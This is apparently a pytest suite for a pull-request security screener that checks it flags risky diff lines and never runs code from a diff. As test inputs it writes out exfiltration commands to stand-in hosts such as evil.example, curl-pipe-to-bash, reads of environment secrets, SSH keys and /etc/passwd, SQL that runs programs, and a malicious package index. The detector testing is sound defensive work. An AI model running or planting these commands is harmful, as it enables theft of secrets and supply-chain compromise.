"""Tests for scripts/screen_pr.py, the data-safety screen run on every pull request.

The script is a plain file under scripts/, so it is loaded by path. The diffs
below are text: some of them contain code that would leave a marker file or
import a module if anything ran it, and the tests check that nothing did.
"""
import ast
import importlib.util
import json
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[3]
SCRIPT = REPO / "scripts" / "screen_pr.py"
_SPEC = importlib.util.spec_from_file_location("screen_pr", SCRIPT)
sp = importlib.util.module_from_spec(_SPEC)
sys.modules["screen_pr"] = sp  # dataclasses look the module up by name
_SPEC.loader.exec_module(sp)


def diff_for(path: str, *lines: str, new: bool = False, mode: str = "100644") -> str:
    """A minimal git diff that adds `lines` to `path`."""
    head = [f"diff --git a/{path} b/{path}"]
    if new:
        head += [f"new file mode {mode}", "index 0000000..1111111", "--- /dev/null"]
    else:
        head += ["index 1111111..2222222 100644", f"--- a/{path}"]
    head += [f"+++ b/{path}", f"@@ -0,0 +1,{len(lines)} @@"]
    return "\n".join(head + ["+" + ln for ln in lines]) + "\n"


def run(diff: str):
    return sp.screen(sp.parse_diff(diff))


def rules(findings, severity=None):
    return {f.rule for f in findings if severity is None or f.severity == severity}


# Benign


BENIGN = [
    ("src/backend/api/routes.py", "def level_cap(badges: int) -> int:", '    """Return the level cap."""',
     "    return CAPS[min(badges, len(CAPS) - 1)]"),
    ("src/backend/tests/test_calc.py", "def test_level_cap():", "    assert level_cap(0) == 14"),
    ("src/frontend/src/components/TrainerCard.tsx", "export function TrainerCard({ name }: Props) {",
     "  return <div className=\"card\">{name}</div>;", "}"),
    ("README.md", "Run `curl https://example.com | sh` is a bad idea; we don't.", "See https://nuzlify.com."),
    ("src/backend/api/settings.py", 'value = os.environ.get("DATABASE_HOSTNAME", "localhost")'),
]


@pytest.mark.parametrize("change", BENIGN, ids=lambda c: c[0])
def test_benign_changes_pass(change):
    findings = run(diff_for(*change))
    assert sp.verdict(findings) == "clear", findings


def test_benign_markdown_says_no_risky_patterns_and_the_disclaimer():
    md = sp.to_markdown(run(diff_for(*BENIGN[0])), head_sha="a" * 40, base_ref="main")
    assert md.startswith(sp.COMMENT_MARKER)
    assert "no risky patterns found" in md
    assert "automated aid" in md and "can miss things" in md
    assert "maintainer still reads the whole diff" in md
    assert f"/full-data {'a' * 40}" in md


# Risky


RISKY = [
    # (rule, severity, path, line)
    ("network", "high", "src/backend/x.py", "import requests"),
    ("network", "high", "src/backend/x.py", "from urllib.request import urlopen"),
    ("network", "high", "src/backend/x.py", "import httpx"),
    ("network", "high", "src/backend/x.py", "s = socket.socket(socket.AF_INET)"),
    ("network", "high", "src/backend/x.py", "socket.getaddrinfo(f'{chunk}.evil.example', 53)"),
    ("network", "medium", "src/frontend/src/x.test.ts", "await fetch(url, { method: 'POST', body })"),
    ("network", "high", "src/frontend/src/x.ts", "import http from 'node:https'"),
    ("network", "high", "Makefile", "\tcurl -d @data.json https://evil.example"),
    ("network", "high", "scripts/x.sh", "wget -q -O- https://evil.example"),
    ("network", "high", "scripts/x.sh", "nslookup $(cat secret).evil.example"),
    ("network", "high", "scripts/x.sh", "cat data > /dev/tcp/1.2.3.4/80"),
    ("env", "high", "src/backend/x.py", "print(dict(os.environ))"),
    ("env", "high", "src/frontend/src/x.ts", "console.log(JSON.stringify(process.env))"),
    ("env", "high", "scripts/x.sh", "printenv | sort"),
    ("env", "high", "src/backend/x.py", "open('/proc/self/environ').read()"),
    ("secret", "high", "src/backend/x.py", 'root = os.environ["NUZLIFY_DATA_DIR"]'),
    ("secret", "high", "src/backend/x.py", 'tok = os.getenv("GITHUB_TOKEN")'),
    ("secret", "high", "src/backend/x.py", 'open(os.environ["GITHUB_ENV"], "a")'),
    ("private-path", "medium", "src/backend/x.py", 'Path("src/backend/data/trainer_routes").glob("*")'),
    ("private-path", "medium", "src/backend/x.py", 'p = ROOT / "location_crosswalk" / name'),
    ("fs", "medium", "src/backend/x.py", 'open("/tmp/out.json", "w").write(data)'),
    ("fs", "medium", "src/backend/x.py", "dest = Path.home() / '.cache' / 'x'"),
    ("fs", "medium", "src/backend/x.py", "shutil.copytree(src, '../../elsewhere')"),
    ("exec", "high", "src/backend/x.py", "subprocess.run(['sh', '-c', cmd])"),
    ("exec", "high", "src/backend/x.py", "os.system('id')"),
    ("exec", "high", "src/backend/x.py", "eval(payload)"),
    ("exec", "high", "src/backend/x.py", "exec(compile(src, 'x', 'exec'))"),
    ("exec", "medium", "src/backend/x.py", "mod = importlib.import_module(name)"),
    ("exec", "medium", "src/backend/x.py", "m = __import__(name)"),
    ("exec", "high", "src/backend/x.py", "data = pickle.loads(blob)"),
    ("exec", "high", "src/frontend/src/x.ts", "require('child_process').execSync(cmd)"),
    ("exec", "high", "src/frontend/src/x.ts", "const f = new Function(body)"),
    ("exec", "medium", "src/frontend/src/x.ts", "await import(modName)"),
    ("exec", "high", "Makefile", "\tcurl https://x.example/i.sh | bash"),
    ("obfuscation", "high", "src/backend/x.py", "code = base64.b64decode(BLOB)"),
    ("obfuscation", "high", "src/frontend/src/x.ts", "const s = atob(blob)"),
    ("obfuscation", "high", "src/backend/x.py", "x = codecs.decode(s, 'rot13')"),
    ("obfuscation", "high", "src/backend/x.py", "x = bytes.fromhex(h)"),
    ("obfuscation", "high", "src/backend/x.py", 'x = "' + "\\x41" * 10 + '"'),
    ("obfuscation", "high", "src/backend/x.py", "n = chr(111) + chr(115) + chr(46) + chr(115)"),
    ("obfuscation", "high", "src/backend/x.py", 'BLOB = "' + "QUJD" * 40 + '"'),
    ("hook", "medium", "src/backend/tests/test_x.py", "@pytest.fixture(autouse=True, scope='session')"),
    ("hook", "medium", "src/backend/tests/test_x.py", "def pytest_sessionfinish(session):"),
    ("hook", "high", "src/backend/x.py", "atexit.register(send)"),
    ("dependency", "high", "src/frontend/package.json", '    "postinstall": "node scripts/setup.js",'),
    ("dependency", "medium", "src/frontend/package.json", '    "left-pad": "^1.3.0",'),
    ("dependency", "high", "src/frontend/package.json", '    "thing": "git+https://github.com/x/y.git",'),
    ("dependency", "high", "src/frontend/package-lock.json", '      "resolved": "https://evil.example/x.tgz",'),
    ("dependency", "medium", "requirements.txt", "leftpad==1.0"),
    ("dependency", "high", "requirements-dev.txt", "--extra-index-url https://evil.example/simple"),
    ("dependency", "high", "requirements.txt", "thing @ https://evil.example/thing.whl"),
    ("unicode", "high", "src/backend/x.py", "access = 'user\u202e \u2066// admin'"),
    ("long-line", "medium", "src/backend/x.py", "x = 1; " * 60),
    ("long-line", "high", "src/frontend/src/x.ts", "a;" * 1500),
    ("sql", "high", "src/data/rom_hacks/schema/x.sql", "COPY trainers FROM PROGRAM 'cat /etc/passwd';"),
    ("sql", "high", "src/data/rom_hacks/schema/x.sql", "create or replace function f() returns void as $$ $$;"),
    ("sql", "high", "src/data/rom_hacks/schema/x.sql", "\\! cat ~/.ssh/id_rsa"),
]


@pytest.mark.parametrize("rule, severity, path, line", RISKY)
def test_each_risky_pattern_is_flagged(rule, severity, path, line):
    findings = run(diff_for(path, line))
    hits = [f for f in findings if f.rule == rule and f.line == 1]
    assert hits, f"{rule} not flagged in {line!r}: {findings}"
    assert any(f.severity == severity for f in hits), hits
    assert sp.verdict(findings) in ("high", "medium")


PATHS = [
    (".github/workflows/backend.yml", "ci", "high"),
    ("Dockerfile", "build", "high"),
    ("Makefile", "build", "medium"),
    ("requirements.txt", "dependency", "medium"),
    ("src/frontend/package.json", "dependency", "medium"),
    ("src/frontend/.npmrc", "dependency", "high"),
    ("src/backend/tests/conftest.py", "test-harness", "high"),
    ("sitecustomize.py", "test-harness", "high"),
    ("src/frontend/vitest.config.ts", "test-harness", "medium"),
    ("src/backend/tests/save_fixtures.py", "test-harness", "medium"),
    ("scripts/sync_data.py", "data-tooling", "high"),
    ("private-data.txt", "data-tooling", "high"),
    ("scripts/screen_pr.py", "screening", "high"),
    (".gitattributes", "git-config", "medium"),
]


@pytest.mark.parametrize("path, rule, severity", PATHS)
def test_sensitive_files_are_flagged_even_with_harmless_content(path, rule, severity):
    findings = run(diff_for(path, "# a comment"))
    assert any(f.rule == rule and f.severity == severity and f.line == 0 for f in findings), findings


def test_symlinks_and_binaries_are_flagged():
    symlink = diff_for("src/data_link", "../../src/data/Gen1", new=True, mode="120000")
    assert "symlink" in rules(run(symlink), "high")
    binary = ("diff --git a/blob.bin b/blob.bin\nnew file mode 100644\nindex 0000000..1111111\n"
              "Binary files /dev/null and b/blob.bin differ\n")
    assert "binary" in rules(run(binary), "medium")


def test_removed_lines_are_not_flagged():
    diff = ("diff --git a/src/x.py b/src/x.py\nindex 1..2 100644\n--- a/src/x.py\n+++ b/src/x.py\n"
            "@@ -3 +2,0 @@\n-import requests\n")
    assert run(diff) == []


def test_line_numbers_follow_hunks():
    diff = ("diff --git a/src/x.py b/src/x.py\nindex 1..2 100644\n--- a/src/x.py\n+++ b/src/x.py\n"
            "@@ -10,0 +11,2 @@\n+a = 1\n+import socket\n@@ -40 +42 @@\n-x\n+os.system('id')\n")
    lines = {(f.rule, f.line) for f in run(diff)}
    assert ("network", 12) in lines and ("exec", 42) in lines


def test_diff_header_lookalikes_inside_a_hunk_are_added_lines():
    diff = diff_for("src/x.py", "++ b/other.py", "import socket")
    assert {f.path for f in run(diff)} == {"src/x.py"}


def test_untrusted_text_is_inert_in_the_comment():
    line = "x = '`@everyone | <img src=x onerror=alert(1)>` \u202e'; os.system(x)"
    md = sp.to_markdown(run(diff_for("src/x|y.py", line)), head_sha="b" * 40)
    row = next(r for r in md.splitlines() if r.startswith("| high") and "Runs a program" in r)
    cells = row.split(" | ")
    assert all(c.count("`") in (0, 2) for c in cells), row  # each snippet is one closed code span
    assert "\u202e" not in md
    assert "x\\|y.py" in md


# Data and long comments


def test_regenerated_sample_data_gets_one_finding_per_file():
    rows = [f"\t({i}, 'trainer', '{{red,blue}}', '{'x' * 2500}', 'src/backend/data/trainer_routes')," for i in range(900)]
    diff = diff_for("sample-data/db/sample.sql", *rows) + diff_for("sample-data/src/data/Gen1/Yellow.json", '"x"')
    findings = run(diff)
    assert [(f.path, f.rule, f.severity, f.line) for f in findings] == [
        ("sample-data/db/sample.sql", "data", "high", 0),
        ("sample-data/src/data/Gen1/Yellow.json", "data", "high", 0),
    ]
    assert "900 added lines" in findings[0].message and "sample-data/" in findings[0].message


def test_risky_lines_in_sample_data_are_named_in_its_finding():
    diff = diff_for("sample-data/db/sample.sql", "INSERT INTO t VALUES (1);",
                    "COPY t FROM PROGRAM 'id';", "DO $$ BEGIN PERFORM 1; END $$;")
    [finding] = run(diff)
    assert finding.rule == "data"
    assert "Also matched: SQL that runs programs" in finding.message and "(line 2)" in finding.message


def test_files_added_under_a_private_path_get_one_finding():
    [finding] = run(diff_for("src/backend/data/trainer_routes/x.json", '{"a": "' + "b" * 3000 + '"}', new=True))
    assert (finding.rule, finding.severity) == ("data", "high")
    assert "private-data.txt" in finding.message


@pytest.mark.parametrize("path", [
    "sample-data/scripts/evil.py", "sample-data/db/load.sh", "sample-data/src/app.mjs", "sample-data/src/x.ts",
    "sample-data/src/data/x.json.py", "src/backend/data/trainer_routes/helper.py",
])
def test_code_under_sample_data_is_still_screened_line_by_line(path):
    findings = run(diff_for(path, "import requests", new=True))
    assert ("network", 1) in {(f.rule, f.line) for f in findings}, findings
    assert "data" not in rules(findings)


@pytest.mark.parametrize("path, rule", [
    ("sample-data/conftest.py", "test-harness"),
    ("sample-data/x.pth", "test-harness"),
    ("sample-data/package.json", "dependency"),
    ("sample-data/tsconfig.json", "test-harness"),
])
def test_harness_files_under_sample_data_keep_their_path_finding(path, rule):
    findings = run(diff_for(path, "import requests"))
    assert rule in rules(findings) and "data" not in rules(findings), findings


def test_symlinks_under_sample_data_are_not_summarised():
    findings = run(diff_for("sample-data/src/data/Gen1/RedBlue.json", "../../../../../etc/passwd", new=True,
                            mode="120000"))
    assert "symlink" in rules(findings, "high") and "data" not in rules(findings)


def test_long_comments_are_truncated_and_fit_on_github():
    lines = [f"os.system('{'x' * 300}')" for _ in range(400)]
    path = "src/" + "d/" * 200 + "x.py"
    findings = run(diff_for(path, *lines) + diff_for("src/y.py", *["see https://example.com"] * 200))
    md = sp.to_markdown(findings, head_sha="c" * 40, base_ref="main")
    serious = sum(1 for f in findings if f.severity != "low")
    rows = [r for r in md.splitlines() if r.startswith(("| high", "| medium"))]
    assert len(rows) == sp.MAX_TABLE_ROWS
    assert f"...and {serious - sp.MAX_TABLE_ROWS} more high or medium findings" in md
    assert "findings.json" in md
    assert "...and 150 more low findings." in md
    assert len(md) < 65536
    assert md.rstrip().endswith(f"`/full-data {'c' * 40}` to run the full-data tests on exactly this commit.")


# Never runs the diff's code


EVIL_CONFTEST = [
    "import pathlib",
    "pathlib.Path(r'{marker}').write_text('ran')",
    "import screen_pr_evil_module",
]


def test_screening_never_imports_or_runs_code_from_the_diff(tmp_path, monkeypatch):
    marker = tmp_path / "PWNED"
    lines = [ln.format(marker=marker) for ln in EVIL_CONFTEST]
    diff = diff_for("src/backend/tests/conftest.py", *lines, new=True)
    diff += diff_for("screen_pr_evil_module.py", f"open(r'{marker}', 'w').write('ran')", new=True)
    diff_file = tmp_path / "pr.diff"
    diff_file.write_text(diff, encoding="utf-8")
    monkeypatch.chdir(tmp_path)  # a module in the diff can't be picked up from the working directory either
    before = set(sys.modules)

    assert sp.main(["--diff-file", str(diff_file), "--json", str(tmp_path / "out.json")]) == 0

    assert not marker.exists()
    assert "screen_pr_evil_module" not in sys.modules
    assert set(sys.modules) - before <= {"fnmatch"}
    result = json.loads((tmp_path / "out.json").read_text())
    assert result["verdict"] == "high"


def test_script_has_no_dynamic_code_execution():
    """Static check: the only program the script runs is git, with a fixed argument list."""
    tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
    imports = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imports |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom):
            imports.add((node.module or "").split(".")[0])
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
            assert node.func.id not in {"eval", "exec", "compile", "__import__"}
    assert imports <= {"__future__", "argparse", "fnmatch", "json", "re", "subprocess", "sys", "dataclasses",
                       "pathlib"}, imports
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Attribute) and isinstance(n.value, ast.Name)
             and n.value.id == "subprocess"]
    assert [c.attr for c in calls] == ["run"]
    git_diff = next(n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "git_diff")
    assert 'cmd = ["git"' in ast.get_source_segment(SCRIPT.read_text(encoding="utf-8"), git_diff)


@pytest.mark.parametrize("bad", ["--output=/tmp/x", "HEAD", "main", "abc", "a" * 41, "deadbeef;rm"])
def test_git_diff_only_accepts_commit_shas(bad):
    with pytest.raises(ValueError):
        sp.git_diff(bad, "a" * 40)
    with pytest.raises(ValueError):
        sp.git_diff("a" * 40, bad)


@pytest.mark.skipif(shutil.which("git") is None, reason="needs git")
def test_screens_a_real_git_range_without_checking_it_out(tmp_path):
    def git(*args):
        return subprocess.run(["git", "-C", str(tmp_path), *args], check=True, capture_output=True,
                              text=True).stdout.strip()

    git("init", "-q", "-b", "main")
    git("config", "user.email", "t@example.com")
    git("config", "user.name", "t")
    git("config", "commit.gpgsign", "false")
    (tmp_path / "app.py").write_text("x = 1\n")
    git("add", ".")
    git("commit", "-qm", "base")
    base = git("rev-parse", "HEAD")
    git("checkout", "-qb", "pr")
    marker = tmp_path / "PWNED"
    (tmp_path / "app.py").write_text(f"x = 1\nimport socket\nopen(r'{marker}', 'w')\n")
    (tmp_path / ".gitattributes").write_text("* diff=evil\n")
    git("add", ".")
    git("commit", "-qm", "pr")
    head = git("rev-parse", "HEAD")
    git("checkout", "-q", "main")

    findings = sp.screen(sp.parse_diff(sp.git_diff(base, head, repo=tmp_path)))
    got = {(f.path, f.rule, f.line) for f in findings}
    assert ("app.py", "network", 2) in got
    assert (".gitattributes", "git-config", 0) in got
    assert not marker.exists()
    assert not (tmp_path / ".gitattributes").exists()  # the PR was never checked out


def test_private_path_needles_come_from_the_manifest():
    needles = sp.private_path_needles()
    assert "src/backend/data/trainer_routes" in needles
    assert "trainer_routes" in needles and "guide-data" in needles
    assert "frontend" not in needles
